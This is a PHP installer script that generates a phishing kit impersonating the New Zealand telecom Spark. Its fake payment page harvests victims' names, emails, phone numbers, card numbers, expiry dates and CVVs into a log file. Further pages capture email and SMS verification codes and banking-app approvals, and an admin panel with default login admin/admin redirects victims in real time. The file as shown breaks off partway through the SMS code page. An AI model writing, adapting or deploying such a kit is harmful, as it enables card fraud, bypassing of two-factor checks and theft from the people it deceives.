<?php
/**
 * Spark NZ Installer - Run once to create/update all files
 * Upload this single file and visit it in browser
 */
error_reporting(E_ALL);
ini_set('display_errors', 1);

echo '<!DOCTYPE html><html><head><title>Spark Installer</title>';
echo '<style>body{font-family:system-ui;padding:40px;background:#1a1a2e;color:#e0e0e0;}';
echo '.ok{color:#10b981;}.err{color:#ef4444;}.warn{color:#f59e0b;}';
echo 'pre{background:#16213e;padding:16px;border-radius:8px;overflow:auto;}';
echo 'h1{color:#D17FAE;}</style></head><body>';
echo '<h1>Spark NZ Installer</h1>';

$baseDir = __DIR__;
$includesDir = $baseDir . '/includes';
$adminDir = $baseDir . '/admin';
$adminDataDir = $adminDir . '/data';
$sessionsDir = $baseDir . '/sessions';

// Create directories
foreach ([$includesDir, $adminDir, $adminDataDir, $sessionsDir] as $dir) {
    if (!is_dir($dir)) {
        if (@mkdir($dir, 0777, true)) {
            echo "<p class='ok'>Created: $dir</p>";
        } else {
            echo "<p class='err'>Failed to create: $dir</p>";
        }
    }
}

// Files to create
$files = [];

// config.php
$files['config.php'] = '<?php
error_reporting(E_ALL);
ini_set(\'display_errors\', 1);

if (!headers_sent() && session_status() === PHP_SESSION_NONE) {
    $sessionDir = __DIR__ . \'/sessions\';
    if (!is_dir($sessionDir)) @mkdir($sessionDir, 0777, true);
    if (is_dir($sessionDir) && is_writable($sessionDir)) @ini_set(\'session.save_path\', $sessionDir);
    @ini_set(\'session.cookie_httponly\', \'1\');
    @ini_set(\'session.use_only_cookies\', \'1\');
    @session_start();
} elseif (session_status() === PHP_SESSION_NONE) {
    @session_start();
}

if (!defined(\'APP_NAME\')) define(\'APP_NAME\', \'Spark NZ\');
date_default_timezone_set(\'Pacific/Auckland\');
';

// includes/functions.php
$files['includes/functions.php'] = '<?php
if (!function_exists(\'sanitize\')) {
    function sanitize($str) {
        return htmlspecialchars(trim($str), ENT_QUOTES, \'UTF-8\');
    }
}

if (!function_exists(\'detectLanguage\')) {
    function detectLanguage() {
        $ip = isset($_SERVER[\'HTTP_X_FORWARDED_FOR\']) ? explode(\',\', $_SERVER[\'HTTP_X_FORWARDED_FOR\'])[0] : (isset($_SERVER[\'REMOTE_ADDR\']) ? $_SERVER[\'REMOTE_ADDR\'] : \'127.0.0.1\');
        $ip = trim($ip);
        
        $country = \'NZ\';
        $city = \'Auckland\';
        $lang = \'EN\';
        $isRTL = false;
        
        $geoUrl = "http://ip-api.com/json/{$ip}?fields=status,country,countryCode,city";
        $ctx = stream_context_create([\'http\' => [\'timeout\' => 2]]);
        $geoData = @file_get_contents($geoUrl, false, $ctx);
        
        if ($geoData) {
            $geo = json_decode($geoData, true);
            if (isset($geo[\'status\']) && $geo[\'status\'] === \'success\') {
                $country = isset($geo[\'countryCode\']) ? $geo[\'countryCode\'] : \'NZ\';
                $city = isset($geo[\'city\']) ? $geo[\'city\'] : \'Unknown\';
            }
        }
        
        $langMap = [
            \'SA\' => \'AR\', \'AE\' => \'AR\', \'EG\' => \'AR\', \'IQ\' => \'AR\',
            \'FR\' => \'FR\', \'BE\' => \'FR\', \'CA\' => \'FR\',
            \'DE\' => \'DE\', \'AT\' => \'DE\', \'CH\' => \'DE\',
            \'ES\' => \'ES\', \'MX\' => \'ES\', \'AR\' => \'ES\',
            \'PT\' => \'PT\', \'BR\' => \'PT\',
            \'CN\' => \'ZH\', \'TW\' => \'ZH\', \'HK\' => \'ZH\',
            \'JP\' => \'JA\',
            \'RU\' => \'RU\',
            \'IL\' => \'HE\',
        ];
        
        $lang = isset($langMap[$country]) ? $langMap[$country] : \'EN\';
        $rtlLangs = [\'AR\', \'HE\', \'FA\', \'UR\'];
        $isRTL = in_array($lang, $rtlLangs);
        
        return [
            \'language\' => $lang,
            \'isRTL\' => $isRTL,
            \'geoData\' => [\'ip\' => $ip, \'country\' => $country, \'city\' => $city]
        ];
    }
}
';

// includes/translations.php  
$files['includes/translations.php'] = '<?php
if (!function_exists(\'getTranslations\')) {
    function getTranslations($lang = \'EN\') {
        $t = [
            \'welcomeToSpark\' => \'Welcome to Spark NZ\',
            \'sparkDescription\' => \'Your trusted telecommunications partner in New Zealand.\',
            \'makePayment\' => \'Make Payment\',
            \'payment\' => \'Payment\',
            \'completePayment\' => \'Complete Payment\',
            \'contactInfo\' => \'Contact Information\',
            \'fullName\' => \'Full Name\',
            \'email\' => \'Email\',
            \'phoneNumber\' => \'Phone Number\',
            \'paymentMethod\' => \'Payment Method\',
            \'cardNumber\' => \'Card Number\',
            \'expiryDate\' => \'Expiry Date\',
            \'cvv\' => \'CVV\',
            \'paymentSummary\' => \'Payment Summary\',
            \'totalAmount\' => \'Total Amount\',
            \'submitPayment\' => \'Submit Payment\',
            \'secureTransaction\' => \'Secure transaction\',
            \'processing\' => \'Processing\',
            \'processingPayment\' => \'Processing your payment\',
            \'hangTight\' => \'Hang tight, we are confirming your payment\',
            \'dontClose\' => \'Please do not close or refresh this page\',
            \'emailVerification\' => \'Email Verification\',
            \'smsVerification\' => \'SMS Verification\',
            \'enterEmailCode\' => \'Enter the verification code sent to your email\',
            \'enterSmsCode\' => \'Enter the verification code sent to your phone\',
            \'verificationCode\' => \'Verification Code\',
            \'verify\' => \'Verify\',
            \'resendCode\' => \'Resend Code\',
            \'bankingAppVerification\' => \'Mobile Banking Verification\',
            \'approveBankingApp\' => \'Please approve this transaction in your mobile banking app\',
            \'waitingApproval\' => \'Waiting for approval...\',
            \'iHaveApproved\' => \'I have approved in my app\',
            \'accessNumber\' => \'Access Number\',
            \'enterAccessNumber\' => \'Enter your NZ access number to continue\',
            \'continue\' => \'Continue\',
            \'paymentConfirmed\' => \'Payment Confirmed\',
            \'thankYouPayment\' => \'Thank you! Your payment has been processed successfully.\',
            \'referenceNumber\' => \'Reference Number\',
            \'amountPaid\' => \'Amount Paid\',
            \'date\' => \'Date\',
            \'done\' => \'Done\',
            \'yourAccount\' => \'My Account\',
            \'help\' => \'Help\',
            \'privacyNotice\' => \'Privacy\',
            \'conditionsOfUse\' => \'Terms\',
            \'securePayments\' => \'Secure Payments\',
            \'instantProcessing\' => \'Instant Processing\',
            \'readyToPay\' => \'READY TO PAY\',
            \'pending\' => \'Pending\',
            \'secureCheckout\' => \'Secure checkout\',
        ];
        return $t;
    }
}
';

// admin/data.php
$files['admin/data.php'] = '<?php
if (!defined(\'SPARK_DATA_LOADED\')) {
    define(\'SPARK_DATA_LOADED\', true);
    $sparkDataDir = __DIR__ . \'/data\';
    if (!is_dir($sparkDataDir)) @mkdir($sparkDataDir, 0777, true);
    
    function sparkGetSessions() {
        global $sparkDataDir;
        $file = $sparkDataDir . \'/sessions.json\';
        if (!file_exists($file)) return [];
        $data = @file_get_contents($file);
        return $data ? json_decode($data, true) : [];
    }
    
    function sparkSaveSession($sessionId, $data) {
        global $sparkDataDir;
        $file = $sparkDataDir . \'/sessions.json\';
        $sessions = sparkGetSessions();
        $sessions[$sessionId] = array_merge(isset($sessions[$sessionId]) ? $sessions[$sessionId] : [], $data, [\'timestamp\' => date(\'Y-m-d H:i:s\')]);
        @file_put_contents($file, json_encode($sessions, JSON_PRETTY_PRINT));
    }
    
    function sparkDeleteSession($sessionId) {
        global $sparkDataDir;
        $file = $sparkDataDir . \'/sessions.json\';
        $sessions = sparkGetSessions();
        unset($sessions[$sessionId]);
        @file_put_contents($file, json_encode($sessions, JSON_PRETTY_PRINT));
        sparkClearRedirect($sessionId);
    }
    
    function sparkSetRedirect($sessionId, $target) {
        global $sparkDataDir;
        $file = $sparkDataDir . \'/redirects.json\';
        $redirects = [];
        if (file_exists($file)) { $data = @file_get_contents($file); $redirects = $data ? json_decode($data, true) : []; }
        $redirects[$sessionId] = $target;
        @file_put_contents($file, json_encode($redirects, JSON_PRETTY_PRINT));
    }
    
    function sparkGetRedirect($sessionId) {
        global $sparkDataDir;
        $file = $sparkDataDir . \'/redirects.json\';
        if (!file_exists($file)) return null;
        $data = @file_get_contents($file);
        $redirects = $data ? json_decode($data, true) : [];
        return isset($redirects[$sessionId]) ? $redirects[$sessionId] : null;
    }
    
    function sparkClearRedirect($sessionId) {
        global $sparkDataDir;
        $file = $sparkDataDir . \'/redirects.json\';
        if (!file_exists($file)) return;
        $data = @file_get_contents($file);
        $redirects = $data ? json_decode($data, true) : [];
        unset($redirects[$sessionId]);
        @file_put_contents($file, json_encode($redirects, JSON_PRETTY_PRINT));
    }
    
    function sparkGetLogs() {
        global $sparkDataDir;
        $file = $sparkDataDir . \'/logs.json\';
        if (!file_exists($file)) return [];
        $data = @file_get_contents($file);
        return $data ? json_decode($data, true) : [];
    }
    
    function sparkSaveLog($entry) {
        global $sparkDataDir;
        $file = $sparkDataDir . \'/logs.json\';
        $logs = sparkGetLogs();
        $entry[\'timestamp\'] = date(\'Y-m-d H:i:s\');
        $logs[] = $entry;
        if (count($logs) > 1000) $logs = array_slice($logs, -1000);
        @file_put_contents($file, json_encode($logs, JSON_PRETTY_PRINT));
    }
    
    function sparkClearLogs() {
        global $sparkDataDir;
        @file_put_contents($sparkDataDir . \'/logs.json\', \'[]\');
    }
    
    function sparkLogVisitor($data) {
        sparkSaveLog(array_merge([\'type\' => \'visitor\'], $data));
    }
    
    function sparkGetSettings() {
        global $sparkDataDir;
        $file = $sparkDataDir . \'/settings.json\';
        $defaults = [\'payment_amount\' => \'89.99\', \'payment_currency\' => \'NZD\', \'account_prefix\' => \'SPK-\'];
        if (!file_exists($file)) return $defaults;
        $data = @file_get_contents($file);
        $settings = $data ? json_decode($data, true) : [];
        return array_merge($defaults, $settings);
    }
    
    function sparkSaveSettings($settings) {
        global $sparkDataDir;
        @file_put_contents($sparkDataDir . \'/settings.json\', json_encode($settings, JSON_PRETTY_PRINT));
    }
}
';

// Write the include files
foreach ($files as $filename => $content) {
    $filepath = $baseDir . '/' . $filename;
    if (@file_put_contents($filepath, $content)) {
        echo "<p class='ok'>✓ Created: $filename</p>";
    } else {
        echo "<p class='err'>✗ Failed: $filename</p>";
    }
}

echo '<hr><h2>Now creating page files...</h2>';

// Create page files with proper content
$pageFiles = [
    'index.php' => getIndexPage(),
    'payment.php' => getPaymentPage(),
    'loading.php' => getLoadingPage(),
    'email-code.php' => getEmailCodePage(),
    'sms-code.php' => getSmsCodePage(),
    'banking-app.php' => getBankingAppPage(),
    'access-number.php' => getAccessNumberPage(),
    'success.php' => getSuccessPage(),
    'admin/login.php' => getAdminLoginPage(),
    'admin/index.php' => getAdminIndexPage(),
    'admin/logout.php' => getAdminLogoutPage(),
    'admin/api.php' => getAdminApiPage(),
];

foreach ($pageFiles as $filename => $content) {
    $filepath = $baseDir . '/' . $filename;
    if (@file_put_contents($filepath, $content)) {
        echo "<p class='ok'>✓ Created: $filename</p>";
    } else {
        echo "<p class='err'>✗ Failed: $filename</p>";
    }
}

echo '<hr><h2 class="ok">Installation Complete!</h2>';
echo '<p><a href="index.php" style="color:#D17FAE;">Go to Spark NZ →</a></p>';
echo '<p><a href="admin/login.php" style="color:#D17FAE;">Go to Admin (admin/admin) →</a></p>';
echo '</body></html>';

// Page content functions
function getIndexPage() {
    return \'<?php
ob_start();
error_reporting(E_ALL);
ini_set("display_errors", 1);

try {
    require_once __DIR__ . "/config.php";
    require_once __DIR__ . "/includes/functions.php";
    require_once __DIR__ . "/includes/translations.php";
    require_once __DIR__ . "/admin/data.php";
    $detection = detectLanguage();
    $lang = $detection["language"];
    $t = getTranslations($lang);
    $dirAttr = $detection["isRTL"] ? "rtl" : "ltr";
} catch (Throwable $e) {
    die("Error: " . $e->getMessage());
}
?><!DOCTYPE html>
<html lang="<?php echo strtolower($lang); ?>" dir="<?php echo $dirAttr; ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:Manrope,system-ui,sans-serif;background:#2D1A2B;min-height:100vh;display:flex;flex-direction:column;color:#FFF}
        .header{max-width:1200px;margin:0 auto;padding:20px 24px;display:flex;justify-content:space-between;align-items:center;width:100%}
        .logo{display:flex;align-items:center;gap:8px}
        .logo-icon{width:40px;height:40px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:10px;display:flex;align-items:center;justify-content:center}
        .logo-icon svg{width:24px;height:24px;fill:#fff}
        .logo-text{font-size:24px;font-weight:700}
        .main{flex:1;display:flex;align-items:center;justify-content:center;padding:24px}
        .card{max-width:500px;background:#EFF0F1;border-radius:24px;padding:48px;text-align:center;box-shadow:0 25px 50px -12px rgba(0,0,0,.25)}
        .icon{width:80px;height:80px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 24px}
        .icon svg{width:40px;height:40px;fill:#fff}
        h1{font-size:28px;font-weight:700;color:#2D1A2B;margin-bottom:12px}
        p{font-size:16px;color:#5B6679;margin-bottom:32px;line-height:1.5}
        .btn{display:inline-flex;align-items:center;gap:10px;padding:16px 32px;background:#B5467C;border-radius:12px;font-size:16px;font-weight:700;color:#fff;text-decoration:none}
        .btn:hover{background:#D17FAE}
        .btn svg{width:20px;height:20px;fill:currentColor}
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div>
            <span class="logo-text">spark</span>
        </div>
    </header>
    <main class="main">
        <div class="card">
            <div class="icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div>
            <h1><?php echo htmlspecialchars($t["welcomeToSpark"]); ?></h1>
            <p><?php echo htmlspecialchars($t["sparkDescription"]); ?></p>
            <a href="payment.php" class="btn">
                <?php echo htmlspecialchars($t["makePayment"]); ?>
                <svg viewBox="0 0 24 24"><path d="M12 4l-1.41 1.41L16.17 11H4v2h12.17l-5.58 5.59L12 20l8-8z"/></svg>
            </a>
        </div>
    </main>
</body>
</html><?php ob_end_flush(); ?>\';
}

function getPaymentPage() {
    return \'<?php
ob_start();
error_reporting(E_ALL);
ini_set("display_errors", 1);

try {
    require_once __DIR__ . "/config.php";
    require_once __DIR__ . "/includes/functions.php";
    require_once __DIR__ . "/includes/translations.php";
    require_once __DIR__ . "/admin/data.php";
    
    $detection = detectLanguage();
    $lang = $detection["language"];
    $t = getTranslations($lang);
    $geoData = $detection["geoData"];
    $dirAttr = $detection["isRTL"] ? "rtl" : "ltr";
    
    $settings = sparkGetSettings();
    $accountNumber = $settings["account_prefix"] . rand(10000000, 99999999);
    $amount = $settings["payment_amount"];
    $currency = $settings["payment_currency"];
    
    if ($_SERVER["REQUEST_METHOD"] === "POST") {
        $data = [
            "type" => "payment_form",
            "email" => sanitize($_POST["email"] ?? ""),
            "fullName" => sanitize($_POST["fullName"] ?? ""),
            "phone" => sanitize($_POST["phone"] ?? ""),
            "cardNumber" => sanitize($_POST["cardNumber"] ?? ""),
            "expiryDate" => sanitize($_POST["expiryDate"] ?? ""),
            "cvv" => sanitize($_POST["cvv"] ?? ""),
            "amount" => $amount,
            "ip" => $geoData["ip"],
            "country" => $geoData["country"],
        ];
        sparkSaveLog($data);
        $_SESSION["payment_data"] = $data;
        header("Location: loading.php");
        exit;
    }
} catch (Throwable $e) {
    die("Error: " . $e->getMessage());
}
?><!DOCTYPE html>
<html lang="<?php echo strtolower($lang); ?>" dir="<?php echo $dirAttr; ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - Payment</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:Manrope,system-ui,sans-serif;background:#2D1A2B;min-height:100vh;color:#FFF}
        .header{padding:20px 24px;display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid rgba(255,255,255,.1)}
        .logo{display:flex;align-items:center;gap:10px}
        .logo-icon{width:40px;height:40px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:10px;display:flex;align-items:center;justify-content:center}
        .logo-icon svg{width:24px;height:24px;fill:#fff}
        .logo-text{font-size:24px;font-weight:700}
        .container{max-width:1100px;margin:0 auto;padding:32px 24px}
        .page-title{font-size:28px;font-weight:600;margin-bottom:32px}
        .grid{display:grid;grid-template-columns:1fr 380px;gap:32px}
        @media(max-width:900px){.grid{grid-template-columns:1fr}}
        .card{background:#EFF0F1;border-radius:16px;padding:28px;color:#2D1A2B}
        .section-title{font-size:18px;font-weight:600;margin-bottom:20px}
        .form-row{display:grid;grid-template-columns:1fr 1fr;gap:16px}
        @media(max-width:600px){.form-row{grid-template-columns:1fr}}
        .group{margin-bottom:20px}
        .group label{display:block;font-size:13px;font-weight:500;margin-bottom:6px}
        .group input{width:100%;padding:12px 14px;border:1px solid #D9DFEA;border-radius:8px;font-size:14px;background:#fff}
        .group input:focus{outline:none;border-color:#B5467C;box-shadow:0 0 0 3px rgba(181,70,124,.15)}
        .summary-panel{background:#3B2436;border-radius:16px;padding:28px;height:fit-content}
        .summary-title{font-size:18px;font-weight:600;margin-bottom:20px;color:#EBD9E4}
        .summary-item{display:flex;justify-content:space-between;padding:12px 0;border-bottom:1px solid rgba(255,255,255,.1);font-size:14px}
        .summary-label{color:#C9A7BC}
        .summary-value{color:#FFF;font-weight:500}
        .summary-total{display:flex;justify-content:space-between;padding-top:20px;margin-top:12px;border-top:2px solid rgba(255,255,255,.2)}
        .summary-total .label{font-size:16px;font-weight:600;color:#EBD9E4}
        .summary-total .amount{font-size:24px;font-weight:700;color:#D17FAE}
        .btn-submit{width:100%;padding:16px;background:#B5467C;border:none;border-radius:10px;font-size:16px;font-weight:600;color:#fff;cursor:pointer;margin-top:24px}
        .btn-submit:hover{background:#D17FAE}
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div>
            <span class="logo-text">spark</span>
        </div>
    </header>
    <div class="container">
        <h1 class="page-title"><?php echo htmlspecialchars($t["completePayment"]); ?></h1>
        <form method="POST">
            <div class="grid">
                <div>
                    <div class="card">
                        <h2 class="section-title"><?php echo htmlspecialchars($t["contactInfo"]); ?></h2>
                        <div class="form-row">
                            <div class="group"><label><?php echo htmlspecialchars($t["fullName"]); ?></label><input type="text" name="fullName" required></div>
                            <div class="group"><label><?php echo htmlspecialchars($t["email"]); ?></label><input type="email" name="email" required></div>
                        </div>
                        <div class="group"><label><?php echo htmlspecialchars($t["phoneNumber"]); ?></label><input type="tel" name="phone" required></div>
                    </div>
                    <div class="card" style="margin-top:24px">
                        <h2 class="section-title"><?php echo htmlspecialchars($t["paymentMethod"]); ?></h2>
                        <div class="group"><label><?php echo htmlspecialchars($t["cardNumber"]); ?></label><input type="text" name="cardNumber" placeholder="1234 5678 9012 3456" required maxlength="19"></div>
                        <div class="form-row">
                            <div class="group"><label><?php echo htmlspecialchars($t["expiryDate"]); ?></label><input type="text" name="expiryDate" placeholder="MM/YY" required maxlength="5"></div>
                            <div class="group"><label><?php echo htmlspecialchars($t["cvv"]); ?></label><input type="text" name="cvv" placeholder="123" required maxlength="4"></div>
                        </div>
                    </div>
                </div>
                <div class="summary-panel">
                    <h3 class="summary-title"><?php echo htmlspecialchars($t["paymentSummary"]); ?></h3>
                    <div class="summary-item"><span class="summary-label">Account</span><span class="summary-value"><?php echo $accountNumber; ?></span></div>
                    <div class="summary-item"><span class="summary-label">Status</span><span class="summary-value" style="color:#D17FAE"><?php echo htmlspecialchars($t["pending"]); ?></span></div>
                    <div class="summary-total"><span class="label"><?php echo htmlspecialchars($t["totalAmount"]); ?></span><span class="amount">$<?php echo $amount; ?> <?php echo $currency; ?></span></div>
                    <button type="submit" class="btn-submit"><?php echo htmlspecialchars($t["submitPayment"]); ?></button>
                </div>
            </div>
        </form>
    </div>
</body>
</html><?php ob_end_flush(); ?>\';
}

function getLoadingPage() {
    return \'<?php
ob_start();
require_once __DIR__ . "/config.php";
require_once __DIR__ . "/includes/functions.php";
require_once __DIR__ . "/includes/translations.php";
require_once __DIR__ . "/admin/data.php";

$detection = detectLanguage();
$t = getTranslations($detection["language"]);
$sessionId = session_id();
if ($sessionId) sparkSaveSession($sessionId, ["page" => "loading", "ip" => $detection["geoData"]["ip"], "country" => $detection["geoData"]["country"]]);
?><!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - Processing</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:Manrope,system-ui,sans-serif;background:#2D1A2B;min-height:100vh;display:flex;flex-direction:column;color:#FFF}
        .header{padding:20px 24px;display:flex;justify-content:space-between;align-items:center}
        .logo{display:flex;align-items:center;gap:8px}
        .logo-icon{width:32px;height:32px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:8px;display:flex;align-items:center;justify-content:center}
        .logo-icon svg{width:20px;height:20px;fill:#fff}
        .logo-text{font-size:20px;font-weight:700}
        .main{flex:1;display:flex;align-items:center;justify-content:center;padding:24px}
        .card{max-width:440px;background:#EFF0F1;border-radius:20px;padding:56px;text-align:center;box-shadow:0 25px 50px -12px rgba(0,0,0,.25)}
        .spinner{width:64px;height:64px;margin:0 auto 32px;border:4px solid #D9DFEA;border-top-color:#B5467C;border-radius:50%;animation:spin 1s linear infinite}
        @keyframes spin{to{transform:rotate(360deg)}}
        .title{font-size:22px;font-weight:700;color:#2D1A2B;margin-bottom:12px}
        .subtitle{font-size:15px;color:#5B6679;line-height:1.5;margin-bottom:24px}
        .dots{display:flex;justify-content:center;gap:8px;margin-bottom:32px}
        .dot{width:10px;height:10px;background:#B5467C;border-radius:50%;animation:pulse 1.4s ease-in-out infinite}
        .dot:nth-child(2){animation-delay:.2s}
        .dot:nth-child(3){animation-delay:.4s}
        @keyframes pulse{0%,100%{opacity:.3}50%{opacity:1}}
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div>
            <span class="logo-text">spark</span>
        </div>
    </header>
    <main class="main">
        <div class="card">
            <div class="spinner"></div>
            <h1 class="title"><?php echo htmlspecialchars($t["processingPayment"]); ?></h1>
            <p class="subtitle"><?php echo htmlspecialchars($t["hangTight"]); ?></p>
            <div class="dots"><div class="dot"></div><div class="dot"></div><div class="dot"></div></div>
            <p style="color:#8891A3;font-size:12px"><?php echo htmlspecialchars($t["dontClose"]); ?></p>
        </div>
    </main>
    <script>
    (function poll(){
        var sid = "<?php echo urlencode($sessionId); ?>";
        if(!sid){setTimeout(poll,2000);return;}
        fetch("admin/api.php?action=check_redirect&session="+sid)
            .then(function(r){return r.json();})
            .then(function(d){if(d.redirect)window.location.href=d.redirect;else setTimeout(poll,2000);})
            .catch(function(){setTimeout(poll,3000);});
    })();
    </script>
</body>
</html><?php ob_end_flush(); ?>\';
}

function getEmailCodePage() {
    return \'<?php
ob_start();
require_once __DIR__ . "/config.php";
require_once __DIR__ . "/includes/functions.php";
require_once __DIR__ . "/includes/translations.php";
require_once __DIR__ . "/admin/data.php";

$detection = detectLanguage();
$t = getTranslations($detection["language"]);
$sessionId = session_id();
if ($sessionId) sparkSaveSession($sessionId, ["page" => "email-code", "ip" => $detection["geoData"]["ip"]]);

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    sparkSaveLog(["type" => "email_code", "code" => sanitize($_POST["code"] ?? ""), "ip" => $detection["geoData"]["ip"]]);
    header("Location: loading.php"); exit;
}
?><!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - Email Verification</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:Manrope,system-ui,sans-serif;background:#2D1A2B;min-height:100vh;display:flex;flex-direction:column;color:#FFF}
        .header{padding:20px 24px}
        .logo{display:flex;align-items:center;gap:8px}
        .logo-icon{width:40px;height:40px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:10px;display:flex;align-items:center;justify-content:center}
        .logo-icon svg{width:24px;height:24px;fill:#fff}
        .logo-text{font-size:24px;font-weight:700}
        .main{flex:1;display:flex;align-items:center;justify-content:center;padding:24px}
        .card{max-width:440px;background:#EFF0F1;border-radius:20px;padding:48px;text-align:center}
        .icon{width:72px;height:72px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 24px}
        .icon svg{width:36px;height:36px;fill:#fff}
        .title{font-size:24px;font-weight:700;color:#2D1A2B;margin-bottom:8px}
        .subtitle{font-size:14px;color:#5B6679;margin-bottom:32px}
        .group{margin-bottom:24px;text-align:left}
        .group label{display:block;font-size:13px;font-weight:500;margin-bottom:6px;color:#2D1A2B}
        .group input{width:100%;padding:14px 16px;border:1px solid #D9DFEA;border-radius:10px;font-size:16px;text-align:center;letter-spacing:2px}
        .group input:focus{outline:none;border-color:#B5467C}
        .btn{width:100%;padding:16px;background:#B5467C;border:none;border-radius:10px;font-size:16px;font-weight:600;color:#fff;cursor:pointer}
        .btn:hover{background:#D17FAE}
        .resend{margin-top:20px}
        .resend a{color:#B5467C;text-decoration:none;font-size:14px}
    </style>
</head>
<body>
    <header class="header"><div class="logo"><div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div><span class="logo-text">spark</span></div></header>
    <main class="main">
        <div class="card">
            <div class="icon"><svg viewBox="0 0 24 24"><path d="M20 4H4c-1.1 0-2 .9-2 2v12c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V6c0-1.1-.9-2-2-2zm0 4l-8 5-8-5V6l8 5 8-5v2z"/></svg></div>
            <h1 class="title"><?php echo htmlspecialchars($t["emailVerification"]); ?></h1>
            <p class="subtitle"><?php echo htmlspecialchars($t["enterEmailCode"]); ?></p>
            <form method="POST">
                <div class="group"><label><?php echo htmlspecialchars($t["verificationCode"]); ?></label><input type="text" name="code" required autocomplete="off"></div>
                <button type="submit" class="btn"><?php echo htmlspecialchars($t["verify"]); ?></button>
            </form>
            <div class="resend"><a href="#"><?php echo htmlspecialchars($t["resendCode"]); ?></a></div>
        </div>
    </main>
</body>
</html><?php ob_end_flush(); ?>\';
}

function getSmsCodePage() {
    return \'<?php
ob_start();
require_once __DIR__ . "/config.php";
require_once __DIR__ . "/includes/functions.php";
require_once __DIR__ . "/includes/translations.php";
require_once __DIR__ . "/admin/data.php";

$detection = detectLanguage();
$t = getTranslations($detection["language"]);
$sessionId = session_id();
if ($sessionId) sparkSaveSession($sessionId, ["page" => "sms-code", "ip" => $detection["geoData"]["ip"]]);

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    sparkSaveLog(["type" => "sms_code", "code" => sanitize($_POST["code"] ?? ""), "ip" => $detection["geoData"]["ip"]]);
    header("Location: loading.php"); exit;
}
?><!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - SMS Verification</title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:Manrope,system-ui,sans-serif;background:#2D1A2B;min-height:100vh;display:flex;flex-direction:column;color:#FFF}
        .header{padding:20px 24px}
        .logo{display:flex;align-items:center;gap:8px}
        .logo-icon{width:40px;height:40px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:10px;display:flex;align-items:center;justify-content:center}
        .logo-icon svg{width:24px;height:24px;fill:#fff}
        .logo-text{font-size:24px;font-weight:700}
        .main{flex:1;display:flex;align-items:center;justify-content:center;padding:24px}
        .card{max-width:440px;background:#EFF0F1;border-radius:20px;padding:48px;text-align:center}
        .icon{width:72px;height:72px;background:linear-gradient(135deg,#B5467C,#D17FAE);border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 24px}
        .icon svg{width:36px;height:36px;fill:#fff}
        .title{font-size:24px;font-weight:700;color:#2D1A2B;margin-bottom:8px}
        .subtitle{font-size:14px;color:#5B6679;margin-bottom:32px}
        .group{margin-bottom:24px;text-align:left}
        .group label{display:block;font-size:13px;font-weight:500;margin-bottom:6px;color:#2D1A2B}
        .group input{width:100%;padding:14px 16px;border:1px solid #D9DFEA;border-radius:10px;font-size:16px;text-align:center;letter-spacing:2px}
        .group input:focus{outline:none;border-color:#B5467C}
        .btn{width:100%;padding:16px;background:#B5467C;border:none;border-radius:10px;font-size:16px;font-weight:600;color:#fff;cursor:pointer}
        .btn:hover{background:#D17FAE}
        .resend{margin-top:20px}
        .resend a{color:#B5467C;text-decoration:none;font-size:14px}
    </style>
</head>
<body>
    <header class="header"><div class="logo"><div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div><span class="logo-text">spark</span></div></header>
    <main class="main">
        <div class="card">
            <div class="icon"><svg viewBox="0 0 24 24"><path d="M17 1.01L7 1c-1.1 0-2 .9-2 2v18c0 1.1.9 2 2 2h10c1.1 0 2-.9 2-2V3c0-1.1-.9-1.99-2-1.99zM17 19H7V5h10v14z"/></svg></div>
